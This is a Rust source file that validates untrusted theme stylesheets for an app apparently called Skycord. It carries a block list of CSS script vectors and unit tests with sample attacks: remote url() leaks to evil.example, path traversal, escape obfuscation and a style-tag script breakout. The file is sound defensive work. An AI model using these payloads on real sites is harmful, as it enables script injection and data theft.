//! Stylesheet validation for themes.
//!
//! Themes may ship a stylesheet, but Skycord treats it as untrusted input.
//! The rules are intentionally strict and simple so they are easy to audit:
//!
//! * no remote resources: every `url(...)` must point to a file inside the
//!   package (validated with [`crate::common::validate_package_path`]);
//! * no `@import`, no `image-set()` (accepts bare strings as URLs),
//!   no legacy script vectors (`expression(`, `javascript:`, `behavior:`,
//!   `-moz-binding`);
//! * no backslash escapes (they could hide any of the above) and no `<`
//!   (prevents breaking out of a `<style>` element);
//! * at most [`MAX_CSS_BYTES`].
//!
//! The validator reports *all* problems with line numbers so authors can fix
//! them in one go.

use crate::common::validate_package_path;
use crate::error::ValidationIssue;

pub const MAX_CSS_BYTES: usize = 256 * 1024;

/// Result of a successful validation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CheckedCss {
    /// The stylesheet with comments removed.
    pub css: String,
    /// Package-relative files referenced via `url(...)`, in order of appearance.
    pub referenced_files: Vec<String>,
}

const FORBIDDEN: &[(&str, &str)] = &[
    ("@import", "css.import"),
    ("image-set(", "css.image_set"),
    ("expression(", "css.expression"),
    ("javascript:", "css.javascript"),
    ("vbscript:", "css.javascript"),
    ("behavior:", "css.behavior"),
    ("behavior :", "css.behavior"),
    ("-moz-binding", "css.binding"),
];

/// Remove `/* ... */` comments. Unterminated comments are reported.
fn strip_comments(src: &str, file: &str, issues: &mut Vec<ValidationIssue>) -> String {
    let mut out = String::with_capacity(src.len());
    let mut rest = src;
    while let Some(start) = rest.find("/*") {
        out.push_str(&rest[..start]);
        match rest[start + 2..].find("*/") {
            Some(end) => {
                // keep newlines so line numbers stay correct
                let comment = &rest[start..start + 2 + end + 2];
                out.extend(comment.chars().filter(|c| *c == '\n'));
                rest = &rest[start + 2 + end + 2..];
            }
            None => {
                issues.push(ValidationIssue::new(
                    file,
                    "css.comment",
                    "unterminated comment",
                ));
                return out;
            }
        }
    }
    out.push_str(rest);
    out
}

fn line_of(css: &str, byte: usize) -> usize {
    css[..byte].bytes().filter(|b| *b == b'\n').count() + 1
}

/// Validate a theme stylesheet. `file` is only used for error locations.
pub fn check_stylesheet(src: &str, file: &str) -> Result<CheckedCss, Vec<ValidationIssue>> {
    let mut issues = Vec::new();
    if src.len() > MAX_CSS_BYTES {
        issues.push(ValidationIssue::new(
            file,
            "css.size",
            format!("stylesheet exceeds {} KiB", MAX_CSS_BYTES / 1024),
        ));
        return Err(issues);
    }
    let css = strip_comments(src, file, &mut issues);
    let lower = css.to_ascii_lowercase();

    for (i, c) in css.char_indices() {
        let loc = || format!("{file}:{}", line_of(&css, i));
        match c {
            '\\' => issues.push(ValidationIssue::new(
                loc(),
                "css.escape",
                "backslash escapes are not allowed",
            )),
            '<' => issues.push(ValidationIssue::new(loc(), "css.lt", "'<' is not allowed")),
            c if c.is_control() && !matches!(c, '\n' | '\r' | '\t') => issues.push(
                ValidationIssue::new(loc(), "css.control", "control characters are not allowed"),
            ),
            _ => {}
        }
    }

    for (needle, code) in FORBIDDEN {
        for (pos, _) in lower.match_indices(needle) {
            issues.push(ValidationIssue::new(
                format!("{file}:{}", line_of(&css, pos)),
                code,
                format!("`{needle}` is not allowed in themes"),
            ));
        }
    }

    let mut referenced = Vec::new();
    for (pos, _) in lower.match_indices("url(") {
        let loc = format!("{file}:{}", line_of(&css, pos));
        let after = &css[pos + 4..];
        let Some(end) = after.find(')') else {
            issues.push(ValidationIssue::new(loc, "css.url", "unterminated url("));
            continue;
        };
        let raw = after[..end].trim();
        let target = raw
            .strip_prefix('"')
            .and_then(|s| s.strip_suffix('"'))
            .or_else(|| raw.strip_prefix('\'').and_then(|s| s.strip_suffix('\'')))
            .unwrap_or(raw);
        match validate_package_path(target) {
            Ok(()) => {
                let ext = target.rsplit('.').next().unwrap_or("").to_ascii_lowercase();
                if !crate::theme::ASSET_EXTENSIONS.contains(&ext.as_str()) {
                    issues.push(ValidationIssue::new(
                        loc,
                        "css.url_type",
                        format!(
                            "url() may only reference {:?} files",
                            crate::theme::ASSET_EXTENSIONS
                        ),
                    ));
                } else {
                    referenced.push(target.to_owned());
                }
            }
            Err(why) => issues.push(ValidationIssue::new(
                loc,
                "css.url_remote",
                format!("url() must reference a file inside the package ({why})"),
            )),
        }
    }

    // Unbalanced braces usually mean a broken file; catching it early avoids
    // a theme silently swallowing the rules that come after it.
    let mut depth: i64 = 0;
    for (i, c) in css.char_indices() {
        match c {
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth < 0 {
                    issues.push(ValidationIssue::new(
                        format!("{file}:{}", line_of(&css, i)),
                        "css.braces",
                        "unexpected '}'",
                    ));
                    depth = 0;
                }
            }
            _ => {}
        }
    }
    if depth != 0 {
        issues.push(ValidationIssue::new(file, "css.braces", "unbalanced '{'"));
    }

    if issues.is_empty() {
        Ok(CheckedCss {
            css,
            referenced_files: referenced,
        })
    } else {
        Err(issues)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_plain_css() {
        let r = check_stylesheet(
            "/* hi */\n.a { color: var(--sky-color-text); background: url(\"img/bg.png\"); }",
            "theme.css",
        )
        .unwrap();
        assert_eq!(r.referenced_files, vec!["img/bg.png"]);
        assert!(!r.css.contains("hi"));
    }

    #[test]
    fn rejects_attacks() {
        let cases = [
            "@import url(https://evil.example/x.css);",
            ".a{background:url(https://evil.example/leak?a)}",
            ".a{background:url(//evil.example/x.png)}",
            ".a{background:url(../../secret.png)}",
            ".a{background:image-set(\"https://e.example/x.png\" 1x)}",
            ".a{background:u\\72l(https://e.example)}",
            "</style><script>alert(1)</script>",
            ".a{width:expression(alert(1))}",
            ".a{background:url(img/x.js)}",
            ".a{",
        ];
        for c in cases {
            assert!(check_stylesheet(c, "t.css").is_err(), "should reject: {c}");
        }
    }

    #[test]
    fn reports_line_numbers() {
        let err = check_stylesheet(".a{}\n\n.b{background:url(http://x)}", "t.css").unwrap_err();
        assert!(err.iter().any(|i| i.field == "t.css:3"), "{err:?}");
    }
}
